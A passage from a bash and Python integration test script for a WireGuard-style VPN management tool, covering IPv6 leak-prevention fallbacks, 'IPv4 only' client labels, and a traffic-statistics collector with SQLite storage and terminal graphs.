grep -q "^AllowedIPs = 0.0.0.0/0$" "$V6_DIR/configs/v4peer.conf" || fail "v4peer.conf (-ipv4) should be IPv4-only AllowedIPs"
! grep -q "fd00:" "$V6_DIR/configs/v4peer.conf" || fail "v4peer.conf (-ipv4) leaked ULA"
grep -q "^AllowedIPs = 10.8.1.3/32$" "$V6_DIR/awg0.conf" || fail "server awg0.conf v4peer should be IPv4-only"

if PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -a v4reject --ipv4 -y &>/dev/null; then
  fail "piawg -a should reject --ipv4 long alias"
fi

# Backup & restore validates ip6tables PostDown (2>/dev/null || true) cleanly
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -bk >/dev/null
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -rs 1 -y >/dev/null

# All profiles (including utr) default to dual-stack unless -ipv4 is explicitly passed
PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -obfs utr -y >/dev/null
PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -a utrdual -y >/dev/null
grep -q "^Address = 10.8.1.4/32, fd00:10:8:1::4/128$" "$V6_DIR/configs/utrdual.conf" || fail "utrdual.conf should default to dual-stack Address"
grep -q "^AllowedIPs = 0.0.0.0/0, ::/0$" "$V6_DIR/configs/utrdual.conf" || fail "utrdual.conf should default to dual-stack AllowedIPs"
grep -q "^AllowedIPs = 10.8.1.4/32, fd00:10:8:1::4/128$" "$V6_DIR/awg0.conf" || fail "server awg0.conf utrdual should include ULA /128"

# Graceful fallback checks: MTU < 1280, forwarding=0, disable_ipv6=1, REJECT unsupported, PIAWG_IPV6_BLOCK=0
fb_mtu_out=$(
  PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$V6_DIR" PIAWG_MTU="1200" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$fb_mtu_out" | grep -q "WARNING: IPv6 leak protection is off — clients with IPv6 may leak their real IP (PIAWG_MTU=1200 < 1280)." || fail "MTU=1200 did not emit expected warning (got: $fb_mtu_out)"
grep -q "^Address = 10.8.1.1/24$" "$V6_DIR/awg0.conf" || fail "fallback did not strip ULA from awg0.conf Address"
! grep -q "icmp6-adm-prohibited" "$V6_DIR/awg0.conf" || fail "fallback did not remove ip6tables PostUp/PostDown"

echo "0" > "$V6_PROC/forwarding"
fb_fwd_out=$(
  PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$TMP_ROOT/v6_fb_fwd" PIAWG_HOST="vpn.example.com" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$fb_fwd_out" | grep -q "WARNING: IPv6 leak protection is off — clients with IPv6 may leak their real IP\." || fail "forwarding=0 warning mismatch (got: $fb_fwd_out)"
echo "$fb_fwd_out" | grep -q "HINT: For bridge/ipvlan containers add '--sysctl net.ipv6.conf.all.forwarding=1'; for network_mode: host set 'net.ipv6.conf.all.forwarding=1' on the host OS (e.g. /etc/sysctl.d/)." || fail "forwarding=0 hint mismatch (got: $fb_fwd_out)"
echo "1" > "$V6_PROC/forwarding"

echo "1" > "$V6_PROC/disable_ipv6"
fb_dis_out=$(
  PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$TMP_ROOT/v6_fb_dis" PIAWG_HOST="vpn.example.com" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$fb_dis_out" | grep -q "IPv6 disabled" || fail "disable_ipv6=1 probe failure not reported (got: $fb_dis_out)"
echo "0" > "$V6_PROC/disable_ipv6"

fb_rej_out=$(
  MOCK_V6_NO_REJECT=1 PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$TMP_ROOT/v6_fb_rej" PIAWG_HOST="vpn.example.com" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$fb_rej_out" | grep -q "ip6tables REJECT unsupported" || fail "REJECT unsupported probe failure not reported (got: $fb_rej_out)"

fb_off_out=$(
  PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$TMP_ROOT/v6_fb_off" PIAWG_HOST="vpn.example.com" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$fb_off_out" | grep -q "PIAWG_IPV6_BLOCK=0" || fail "PIAWG_IPV6_BLOCK=0 did not log disabled"
grep -q "^Address = 10.8.1.1/24$" "$TMP_ROOT/v6_fb_off/awg0.conf" || fail "PIAWG_IPV6_BLOCK=0 added ULA"
pass "[IPv6] Enforce leak prevention with auto-probe, ULA + ip6tables REJECT, -ipv4, dual-stack, and graceful fallbacks"

# 28. IPv6: 'IPv4 only' label across client commands (-a, -l, -c, -s, -qr & disabled list)
V4TAG_DIR="$TMP_ROOT/v4_label_test"
V4TAG_PROC="$TMP_ROOT/v4_label_proc"
V4TAG_BIN="$TMP_ROOT/v4_label_bin"
mkdir -p "$V4TAG_PROC" "$V4TAG_BIN"
echo "0" > "$V4TAG_PROC/disable_ipv6"
echo "1" > "$V4TAG_PROC/forwarding"
printf '#!/bin/bash\nexit 0\n' > "$V4TAG_BIN/ip6tables"
printf '#!/bin/bash\necho "MOCK_QR_OUTPUT"\n' > "$V4TAG_BIN/qrencode"
chmod +x "$V4TAG_BIN/ip6tables" "$V4TAG_BIN/qrencode"

PATH="$V4TAG_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V4TAG_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$V4TAG_DIR" PIAWG_HOST="vpn.example.com" PIAWG_SUBNET="10.8.1" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="1" \
  REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null

add_dual_out=$(PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -a dualclient -y)
add_v4_out=$(PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -a routerv4 -ipv4 -y)
! echo "$add_dual_out" | grep -q "IPv4 only" || fail "dual-stack -a unexpectedly showed 'IPv4 only'"
echo "$add_v4_out" | grep -q "IPv4 only" || fail "-a -ipv4 missing 'IPv4 only' indicator (got: $add_v4_out)"

# -l shows '(IPv4 only)' for IPv4-only client and omits it for dual-stack client
list_v4_out=$(PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -l)
echo "$list_v4_out" | grep -q "routerv4 (IPv4 only)" || fail "-l missing 'routerv4 (IPv4 only)' (got: $list_v4_out)"
! echo "$list_v4_out" | grep -q "dualclient (IPv4 only)" || fail "-l falsely labeled dualclient as IPv4 only"

# -s shows '(IPv4 only)' only for IPv4-only client
show_dual_out=$(PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -s dualclient)
show_v4_out=$(PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -s routerv4)
! echo "$show_dual_out" | grep -q "IPv4 only" || fail "-s dualclient unexpectedly showed 'IPv4 only'"
echo "$show_v4_out" | grep -q "Config for routerv4 (IPv4 only)" || fail "-s routerv4 missing '(IPv4 only)' (got: $show_v4_out)"

# -qr shows '(IPv4 only)' only for IPv4-only client
qr_dual_out=$(PATH="$V4TAG_BIN:$PATH" PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -qr dualclient)
qr_v4_out=$(PATH="$V4TAG_BIN:$PATH" PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -qr routerv4)
! echo "$qr_dual_out" | grep -q "IPv4 only" || fail "-qr dualclient unexpectedly showed 'IPv4 only'"
echo "$qr_v4_out" | grep -q "Showing QR code for routerv4 (IPv4 only)" || fail "-qr routerv4 missing '(IPv4 only)' (got: $qr_v4_out)"

# -c shows '(IPv4 only)' only for IPv4-only connected peer
dual_pub=$(cat "$V4TAG_DIR/keys/dualclient_pub")
v4_pub=$(cat "$V4TAG_DIR/keys/routerv4_pub")
V4TAG_AWG="$V4TAG_BIN/mock_awg_c"
cat > "$V4TAG_AWG" << EOF
#!/bin/bash
if [[ "\${1:-}" == "show" ]]; then
  printf 'SERVER_PRIV\tSERVER_PUB\t443\toff\n'
  printf '%s\t(none)\t1.2.3.4:51820\t10.8.1.2/32,fd00:10:8:1::2/128\t1700000000\t1024\t2048\t25\n' "$dual_pub"
  printf '%s\t(none)\t1.2.3.5:51821\t10.8.1.3/32\t1700000000\t512\t1024\t25\n' "$v4_pub"
  exit 0
fi
exec "$MOCK_AWG" "\$@"
EOF
chmod +x "$V4TAG_AWG"
conn_v4_out=$(PIAWG_DIR="$V4TAG_DIR" REAL_AWG="$V4TAG_AWG" "$PIAWG_BIN" -c)
echo "$conn_v4_out" | grep -q "routerv4 (IPv4 only)" || fail "-c missing 'routerv4 (IPv4 only)' (got: $conn_v4_out)"
! echo "$conn_v4_out" | grep -q "dualclient (IPv4 only)" || fail "-c falsely labeled dualclient as IPv4 only"

# Disabled IPv4-only client also keeps '(IPv4 only)' in -l and -c disabled sections
PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -off routerv4 -y >/dev/null
list_dis_out=$(PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -l)
echo "$list_dis_out" | grep -q "^routerv4 (IPv4 only)$" || fail "-l disabled section missing 'routerv4 (IPv4 only)'"
conn_dis_out=$(PIAWG_DIR="$V4TAG_DIR" REAL_AWG="$V4TAG_AWG" "$PIAWG_BIN" -c)
echo "$conn_dis_out" | grep -q "^routerv4 (IPv4 only)$" || fail "-c disabled section missing 'routerv4 (IPv4 only)'"
pass "[IPv6] Show 'IPv4 only' label consistently across -a, -l, -c, -s, -qr, and disabled lists"

# 29. Stats: traffic statistics & live monitor (-stat)
STAT_DIR="$TMP_ROOT/stat_test"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$STAT_DIR" PIAWG_HOST="stat.example.com" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$STAT_DIR" "$PIAWG_BIN" -a iphone -y >/dev/null
PIAWG_DIR="$STAT_DIR" "$PIAWG_BIN" -a laptop -y >/dev/null
PIAWG_DIR="$STAT_DIR" "$PIAWG_BIN" -a ghost -y >/dev/null

# Help commands exit 0 and stay within line width bounds
help_out=$("$PIAWG_BIN" -h)
echo "$help_out" | grep -q -- "::: -stat " || fail "piawg -h missing -stat entry"
python3 - "$help_out" << 'PY' || fail "piawg -h -stat line exceeded 82 chars"
import sys
for line in sys.argv[1].splitlines():
    if "::: -stat " in line:
        assert len(line) <= 82, f"-stat help line too long ({len(line)}): {line}"
PY
stat_help_out=$(PIAWG_DIR="$STAT_DIR" "$PIAWG_BIN" -stat -h)
echo "$stat_help_out" | grep -q "piawg -stat \[option | <client> | awg0\]" || fail "piawg -stat -h missing dynamic awg0 usage"
! echo "$stat_help_out" | grep -q "| all\]" || fail "piawg -stat -h still mentions 'all'"
echo "$stat_help_out" | grep -q "every 1 second" || fail "piawg -stat -h missing 'every 1 second' live refresh text"
! echo "$stat_help_out" | grep -q "every 2 seconds" || fail "piawg -stat -h still mentions 'every 2 seconds'"

# Mock awg transfer with controllable counters (server tx -> Client Down, server rx -> Client Up)
IPHONE_PUB=$(cat "$STAT_DIR/keys/iphone_pub")
LAPTOP_PUB=$(cat "$STAT_DIR/keys/laptop_pub")
GHOST_PUB=$(cat "$STAT_DIR/keys/ghost_pub")
STAT_COUNTER_FILE="$TMP_ROOT/stat_counters.txt"
STAT_AWG="$TMP_ROOT/mock_awg_stat"
cat > "$STAT_AWG" << EOF
#!/bin/bash
if [[ "\${1:-}" == "show" && "\${3:-}" == "transfer" ]]; then
  cat "$STAT_COUNTER_FILE"
  exit 0
fi
if [[ "\${1:-}" == "show" && "\${3:-}" == "latest-handshakes" ]]; then
  printf '%s\t%s\n' "$IPHONE_PUB" "\$(date +%s)"
  printf '%s\t0\n' "$LAPTOP_PUB"
  exit 0
fi
exec "$MOCK_AWG" "\$@"
EOF
chmod +x "$STAT_AWG"

# Poll 1: iphone server_rx=1000000 (1 MB Up), server_tx=10000000 (10 MB Down); laptop 0/0
printf '%s\t1000000\t10000000\n%s\t0\t0\n%s\t500000\t2000000\n' "$IPHONE_PUB" "$LAPTOP_PUB" "$GHOST_PUB" > "$STAT_COUNTER_FILE"
"$ROOT_DIR/bin/piawg-stat" --poll-once --dir "$STAT_DIR" --iface awg0 --awg "$STAT_AWG"
[[ -f "$STAT_DIR/traffic.db" ]] || fail "traffic.db was not created by collector"

# Poll 2: normal increment (+2 MB Up, +20 MB Down for iphone)
printf '%s\t3000000\t30000000\n%s\t0\t0\n%s\t500000\t2000000\n' "$IPHONE_PUB" "$LAPTOP_PUB" "$GHOST_PUB" > "$STAT_COUNTER_FILE"
"$ROOT_DIR/bin/piawg-stat" --poll-once --dir "$STAT_DIR" --iface awg0 --awg "$STAT_AWG"

# Poll 3: simulated container reboot / counter reset (lower raw counters: 500000 rx, 5000000 tx)
printf '%s\t500000\t5000000\n%s\t0\t0\n' "$IPHONE_PUB" "$LAPTOP_PUB" > "$STAT_COUNTER_FILE"
"$ROOT_DIR/bin/piawg-stat" --poll-once --dir "$STAT_DIR" --iface awg0 --awg "$STAT_AWG"

# Verify exact DB totals: Down = 10M + 20M + 5M = 35,000,000; Up = 1M + 2M + 0.5M = 3,500,000
python3 - "$STAT_DIR/traffic.db" "$IPHONE_PUB" << 'PY' || fail "SQLite direction mapping or counter-reset delta mismatch"
import sqlite3, sys
conn = sqlite3.connect(sys.argv[1])
mode = conn.execute("PRAGMA journal_mode;").fetchone()[0].lower()
assert mode == "wal", f"Expected WAL mode, got {mode}"
row = conn.execute(
    "SELECT all_time_down_bytes, all_time_up_bytes FROM peer_state WHERE pubkey = ?",
    (sys.argv[2],),
).fetchone()
assert row == (35000000, 3500000), f"Unexpected all_time bytes: {row}"
s5 = conn.execute("SELECT SUM(down_bytes), SUM(up_bytes) FROM samples_5m WHERE client = 'iphone'").fetchone()
assert s5 == (35000000, 3500000), f"Unexpected samples_5m sums: {s5}"
PY

# Disable laptop (-off) and remove ghost (-r): neither should crash -stat, and laptop must remain viewable
PIAWG_DIR="$STAT_DIR" "$PIAWG_BIN" -off laptop -y >/dev/null
PIAWG_DIR="$STAT_DIR" "$PIAWG_BIN" -r ghost -y >/dev/null

# Add live unflushed delta (+10 MB Down, +1 MB Up) and verify read-only summary + graphs
printf '%s\t1500000\t15000000\n%s\t0\t0\n' "$IPHONE_PUB" "$LAPTOP_PUB" > "$STAT_COUNTER_FILE"
stat_sum_out=$(NO_COLOR=1 PIAWG_DIR="$STAT_DIR" REAL_AWG="$STAT_AWG" "$PIAWG_BIN" -stat)
stat_iphone_out=$(NO_COLOR=1 PIAWG_DIR="$STAT_DIR" REAL_AWG="$STAT_AWG" "$PIAWG_BIN" -stat iphone)
stat_laptop_out=$(NO_COLOR=1 PIAWG_DIR="$STAT_DIR" REAL_AWG="$STAT_AWG" "$PIAWG_BIN" -stat laptop)
stat_all_out=$(NO_COLOR=1 PIAWG_DIR="$STAT_DIR" REAL_AWG="$STAT_AWG" "$PIAWG_BIN" -stat awg0)
stat_live_out=$(NO_COLOR=1 PIAWG_STAT_LIVE_FRAMES=1 PIAWG_DIR="$STAT_DIR" REAL_AWG="$STAT_AWG" "$PIAWG_BIN" -stat -live)

# 'all' must not be treated as an aggregate alias when no client named 'all' exists
stat_all_reject=$(NO_COLOR=1 PIAWG_DIR="$STAT_DIR" REAL_AWG="$STAT_AWG" "$PIAWG_BIN" -stat all 2>&1) && fail "piawg -stat all should have been rejected"
echo "$stat_all_reject" | grep -q "Usage: piawg -stat <client|awg0>" || fail "piawg -stat all rejection missing dynamic usage: $stat_all_reject"

python3 - "$stat_sum_out" "$stat_iphone_out" "$stat_laptop_out" "$stat_live_out" "$stat_all_out" << 'PY' || fail "-stat rendering geometry or NO_COLOR validation failed"
import re, sys

sum_out, ip_out, lap_out, live_out, all_out = sys.argv[1:6]
ansi_re = re.compile(r"\x1b\[[0-9;]*[A-Za-z]")

for label, text in [("summary", sum_out), ("iphone", ip_out), ("laptop", lap_out), ("live", live_out), ("all", all_out)]:
    assert not ansi_re.search(text), f"ANSI escape leaked under NO_COLOR=1 in {label}"

# Summary: split Down/Up rows for iphone, disabled laptop, and TOTAL; no (Down + Up); table lines <= 76 cols
assert "(Down + Up)" not in sum_out, "Summary should not show combined (Down + Up)"
assert "or 'piawg -stat awg0'" in sum_out, "Summary tip missing 'piawg -stat awg0'"
assert "(every 1 second)" in sum_out, "Summary tip missing '(every 1 second)'"
assert "(every 1 second | Enter to exit)" in live_out, "Live header missing '(every 1 second | Enter to exit)'"
assert "every 2 seconds" not in sum_out and "every 2 seconds" not in live_out, "Stale 'every 2 seconds' reference found"
assert "iphone" in sum_out and "laptop" in sum_out and "TOTAL" in sum_out
sum_lines = sum_out.splitlines()
down_rows = [l for l in sum_lines if re.match(r"^(iphone|laptop|TOTAL)\s+Down\s+", l)]
up_rows = [l for l in sum_lines if re.match(r"^\s{10}\s+Up\s+", l)]
assert len(down_rows) == 3, f"Expected 3 Down rows (iphone, laptop, TOTAL), got {len(down_rows)}"
assert len(up_rows) == 3, f"Expected 3 Up rows (iphone, laptop, TOTAL), got {len(up_rows)}"
for line in sum_lines:
    if line.startswith("Tip:") or line.startswith("     Run"):
        assert len(line) <= 96, f"Summary tip too wide ({len(line)}): {line}"
    else:
        assert len(line) <= 76, f"Summary line too wide ({len(line)}): {line}"

# Unified volume precision: MiB/GiB/TiB must have 2 decimal places, KiB must have 1 decimal place
for label, text in [("summary", sum_out), ("iphone_footer", "\n".join(l for l in ip_out.splitlines() if "Total:" in l)), ("all_footer", "\n".join(l for l in all_out.splitlines() if "Total:" in l)), ("live", live_out)]:
    for m in re.finditer(r"(\d+(?:\.\d+)?)\s+(KiB|MiB|GiB|TiB)\b", text):
        num, unit = m.group(1), m.group(2)
        if unit == "KiB":
            assert re.match(r"^\d+\.\d$", num), f"Expected 1 decimal for KiB in {label}: {m.group(0)}"
        else:
            assert re.match(r"^\d+\.\d{2}$", num), f"Expected 2 decimals for {unit} in {label}: {m.group(0)}"

# Graphs: all 4 titles present in client, disabled client, and `<iface>` aggregate
assert "::: Traffic History: awg0 (All Clients)  Updated:" in all_out, "piawg -stat awg0 header mismatch"
for title in (
    '"Daily" Graph (30 minutes / bar)',
    '"Weekly" Graph (3 hours / bar)',
    '"Monthly" Graph (12 hours / bar)',
    '"Yearly" Graph (1 week / bar)',
):
    assert title in ip_out, f"Missing graph title: {title}"
    assert title in lap_out, f"Missing graph title in empty/disabled client: {title}"
    assert title in all_out, f"Missing graph title in -stat all: {title}"

axis_lines = [l for l in ip_out.splitlines() if "├" in l]
assert len(axis_lines) == 4, f"Expected 4 center axes, got {len(axis_lines)}"
expected_steps = [4, 8, 14, 4]
for al, exp_step in zip(axis_lines, expected_steps):
    assert len(al) == 76, f"Expected 76-char center axis (8+68), got {len(al)}: {al!r}"
    assert al[7] == "├", f"Expected '├' at col 7, got {al!r}"
    grid = al[8:]
    tick_pos = [i for i, ch in enumerate(grid) if ch == "┼"]
    assert len(tick_pos) >= 4, f"Too few ticks ({tick_pos}) in {al!r}"
    assert tick_pos[0] < exp_step, f"Leading dashes exceed {exp_step - 1} (first tick at col {tick_pos[0]}): {al!r}"
    diffs = {tick_pos[i] - tick_pos[i - 1] for i in range(1, len(tick_pos))}
    assert diffs == {exp_step}, f"Non-uniform tick intervals {diffs} (expected {exp_step}): {al!r}"

for line in ip_out.splitlines():
    assert len(line) <= 76, f"Graph line too wide ({len(line)}): {line}"
    if "│" in line and "├" not in line and not line.startswith(":::"):
        assert line.index("│") == 7, f"Misaligned Y-axis '│' (col {line.index('│')}): {line!r}"
for line in lap_out.splitlines():
    assert len(line) <= 76, f"Empty client graph line too wide ({len(line)}): {line}"
assert "0 bps" in lap_out and "0 B" in lap_out and "    0B ├" in lap_out
assert "    0B ├" in ip_out and ("MiB │" in ip_out or "KiB │" in ip_out or "GiB │" in ip_out), "Expected KiB/MiB/GiB Y-axis units"
assert "KB │" not in ip_out and "MB │" not in ip_out and "GB │" not in ip_out, "Decimal KB/MB/GB Y-axis labels should not appear"
assert "Ki │" not in ip_out and "Mi │" not in ip_out and "Gi │" not in ip_out, "Abbreviated Ki/Mi/Gi Y-axis labels should not appear"
assert "Max:" in ip_out and "Average:" in ip_out and "Total:" in ip_out, "Expected Max / Average / Total in graph footer"
assert "Current:" not in ip_out and "Avg:" not in ip_out, "Current: and Avg: should not appear in graph footer"

# All 4 graphs (Daily, Weekly, Monthly, Yearly) must render the newest bar at the far right (char index 75, col 67 of 68)
ip_lines = ip_out.splitlines()
for title in (
    '"Daily" Graph (30 minutes / bar)',
    '"Weekly" Graph (3 hours / bar)',
    '"Monthly" Graph (12 hours / bar)',
    '"Yearly" Graph (1 week / bar)',
):
    t_idx = next(i for i, l in enumerate(ip_lines) if title in l)
    lowest_down_row = ip_lines[t_idx + 4]
    assert len(lowest_down_row) == 76, f"Expected 76-char bar row in {title}, got {len(lowest_down_row)}"
    assert lowest_down_row[-1] != " ", f"Expected newest bar at far right (col 67) in {title}: {lowest_down_row!r}"

# Verify Option A uniform label-under-tick alignment on all 4 graphs
graph_specs = [
    ('"Daily" Graph (30 minutes / bar)', "  Hour  ", 2, 4),
    ('"Weekly" Graph (3 hours / bar)', "   Day  ", 1, 8),
    ('"Monthly" Graph (12 hours / bar)', "  Week  ", 2, 14),
    ('"Yearly" Graph (1 week / bar)', "  Week  ", 2, 4),
]
for title, exp_hint, n_rows, exp_step in graph_specs:
    g_idx = next(i for i, l in enumerate(ip_lines) if title in l)
    g_axis = ip_lines[g_idx + 5][8:]
    g_ticks = [i for i, ch in enumerate(g_axis) if ch == "┼"]
    lbl0 = ip_lines[g_idx + 9]
    assert lbl0.startswith(exp_hint), f"Expected {exp_hint!r} on {title}, got: {lbl0!r}"
    r0 = lbl0[8:].ljust(68)
    lbl_pos = [i for i, ch in enumerate(r0) if ch != " "]
    assert lbl_pos == g_ticks, f"Labels {lbl_pos} not directly under ticks {g_ticks} in {title}"
    lbl_diffs = {lbl_pos[i] - lbl_pos[i - 1] for i in range(1, len(lbl_pos))}
    assert lbl_diffs == {exp_step}, f"Non-uniform label spacing {lbl_diffs} in {title}"
    if n_rows == 2:
        r1 = ip_lines[g_idx + 10][8:].ljust(68)
        lbl1_pos = [i for i, ch in enumerate(r1) if ch != " "]
        assert lbl1_pos == g_ticks, f"Second label row {lbl1_pos} misaligned with ticks {g_ticks} in {title}"
        if "Yearly" in title or "Monthly" in title:
            wks = [r0[c] + r1[c] for c in g_ticks]
            assert all(w.isdigit() and 1 <= int(w) <= 53 for w in wks), f"Invalid ISO weeks in {title}: {wks}"

# Live monitor: 5 columns (no All-Time, no Database write), max width <= 76 cols, contains headers and status line
assert "All-Time" not in live_out, "Live monitor should not include combined All-Time column"
assert "Database write:" not in live_out, "Live monitor should not include Database write status"
for line in live_out.splitlines():
    assert len(line) <= 76, f"Live line too wide ({len(line)}): {line}"
for col in ("Client", "Down Rate", "Up Rate", "24-Hour Down", "24-Hour Up", "Interface: awg0"):
    assert col in live_out, f"Live monitor missing '{col}'"
PY

# Verify idempotent SQLite migration on legacy DB + active-time Avg / 10s peak Max + no red ANSI on X-axis labels
python3 -B - "$ROOT_DIR/bin/piawg-stat" "$TMP_ROOT/legacy_mig.db" "$STAT_DIR/awg0.conf" "$STAT_AWG" << 'PY' || fail "Legacy DB migration, speed math, or X-axis color check failed"
import importlib.machinery, importlib.util, io, os, pty, sqlite3, subprocess, sys, time

stat_path, mig_db, conf_path, awg_bin = sys.argv[1:5]
loader = importlib.machinery.SourceFileLoader("piawg_stat", stat_path)
spec = importlib.util.spec_from_loader(loader.name, loader)
mod = importlib.util.module_from_spec(spec)
loader.exec_module(mod)

# 1. Create a pre-migration legacy traffic.db without max_* / active_* columns
now_ts = int(time.time())
b5 = (now_ts // 300) * 300
conn = sqlite3.connect(mig_db)
conn.executescript("""
CREATE TABLE peer_state (
    pubkey TEXT PRIMARY KEY, client TEXT NOT NULL,
    last_raw_rx INTEGER NOT NULL DEFAULT 0, last_raw_tx INTEGER NOT NULL DEFAULT 0,
    last_ts INTEGER NOT NULL DEFAULT 0, all_time_down_bytes INTEGER NOT NULL DEFAULT 0,
    all_time_up_bytes INTEGER NOT NULL DEFAULT 0
);
CREATE TABLE samples_5m (ts INTEGER NOT NULL, client TEXT NOT NULL, down_bytes INTEGER NOT NULL DEFAULT 0, up_bytes INTEGER NOT NULL DEFAULT 0, duration_sec INTEGER NOT NULL DEFAULT 300, PRIMARY KEY (ts, client));
CREATE TABLE samples_30m (ts INTEGER NOT NULL, client TEXT NOT NULL, down_bytes INTEGER NOT NULL DEFAULT 0, up_bytes INTEGER NOT NULL DEFAULT 0, duration_sec INTEGER NOT NULL DEFAULT 1800, PRIMARY KEY (ts, client));
CREATE TABLE samples_2h (ts INTEGER NOT NULL, client TEXT NOT NULL, down_bytes INTEGER NOT NULL DEFAULT 0, up_bytes INTEGER NOT NULL DEFAULT 0, duration_sec INTEGER NOT NULL DEFAULT 7200, PRIMARY KEY (ts, client));
CREATE TABLE samples_1d (ts INTEGER NOT NULL, client TEXT NOT NULL, down_bytes INTEGER NOT NULL DEFAULT 0, up_bytes INTEGER NOT NULL DEFAULT 0, duration_sec INTEGER NOT NULL DEFAULT 86400, PRIMARY KEY (ts, client));
""")
conn.execute("INSERT INTO samples_5m VALUES (?, 'iphone', 10000000, 1000000, 100)", (b5 - 600,))
conn.commit()
conn.close()

# Open RW triggers idempotent migration and preserves legacy row
conn2 = mod.open_db_rw(mig_db)
for t in ("samples_5m", "samples_30m", "samples_2h", "samples_1d"):
    cols = {r[1] for r in conn2.execute(f"PRAGMA table_info({t})")}
    assert {"max_down_bps", "max_up_bps", "active_down_sec", "active_up_sec"}.issubset(cols), f"Migration missed columns on {t}"
legacy_row = conn2.execute("SELECT down_bytes, up_bytes FROM samples_5m WHERE client='iphone'").fetchone()
assert legacy_row == (10000000, 1000000), f"Legacy data lost during migration: {legacy_row}"
conn2.close()

# 2. Verify active-time Avg and 10s peak Max (Current <= Max, Avg not diluted by idle hours)
rows = [
    (b5 - 3600, 10_000_000, 1_000_000, 300, 16_000_000.0, 2_000_000.0, 10, 10),
    (b5 - 600,  10_000_000, 1_000_000, 100, 0.0, 0.0, 0, 0),  # legacy fallback row -> dur=100s
]
max_dn, avg_dn, max_up, avg_up = mod._aggregate_speed_stats(
    rows, 20_000_000, 2_000_000, 0, 0, 10, None, 20_000_000.0, 500_000.0
)
# Active down sec = 10 + 100 = 110s -> Avg = 20MB*8 / 110s ~= 1.4545 Mbps
assert abs(avg_dn - (20_000_000 * 8.0 / 110.0)) < 1.0, f"Active-time Avg mismatch: {avg_dn}"
assert max_dn >= 20_000_000.0 and max_dn >= avg_dn, f"Current <= Max violated: max={max_dn}"
assert max_up == 2_000_000.0 and max_up >= avg_up, f"Up Max mismatch: {max_up}"

# 3. Verify continuous red '│' on non-tick baseline intersection, red '┼' on tick intersection, and no red on X-axis labels
buf = io.StringIO()
orig_stdout = sys.stdout
sys.stdout = buf
try:
    pal = mod.Palette(True)
    mod.render_single_graph(
        pal=pal, title='"Daily" Graph (30 minutes / bar)',
        down_bars=[0]*68, up_bars=[0]*68, total_down=0, total_up=0,
        max_down_bps=0.0, avg_down_bps=0.0, cur_down_bps=0.0,
        max_up_bps=0.0, avg_up_bps=0.0, cur_up_bps=0.0,
        major_ticks=[3 + 4*i for i in range(16)], left_tail=20,
        unit_hint="Hour", label_rows=[["0"]*68, ["0"]*68],
    )
finally:
    sys.stdout = orig_stdout
colored = buf.getvalue().splitlines()
axis_line = next(l for l in colored if "├" in l)
# left_tail=20 is NOT in major_ticks=[3,7,11,15,19,23,...], so baseline must render red '│' (continuous vertical line, no extra '┼')
assert "\033[91m│\033[0m" in axis_line and "\033[91m┼" not in axis_line, f"Expected red '│' (no extra '┼') on non-tick red_col: {axis_line!r}"
hour_idx = next(i for i, l in enumerate(colored) if "Hour" in l)
assert "\033[91m" not in colored[hour_idx] and "\033[91m" not in colored[hour_idx + 1], "Red ANSI leaked onto X-axis labels"

buf_tick = io.StringIO()
orig_stdout_t = sys.stdout
sys.stdout = buf_tick
try:
    mod.render_single_graph(
        pal=mod.Palette(True), title='"Yearly" Graph (1 week / bar)',
        down_bars=[0]*68, up_bars=[0]*68, total_down=0, total_up=0,
        max_down_bps=0.0, avg_down_bps=0.0, cur_down_bps=0.0,
        max_up_bps=0.0, avg_up_bps=0.0, cur_up_bps=0.0,
        major_ticks=[4 * i for i in range(1, 17)], left_tail=16,
        unit_hint="Week", label_rows=[["0"]*68, ["0"]*68],
    )
finally:
    sys.stdout = orig_stdout_t
axis_line_tick = next(l for l in buf_tick.getvalue().splitlines() if "├" in l)
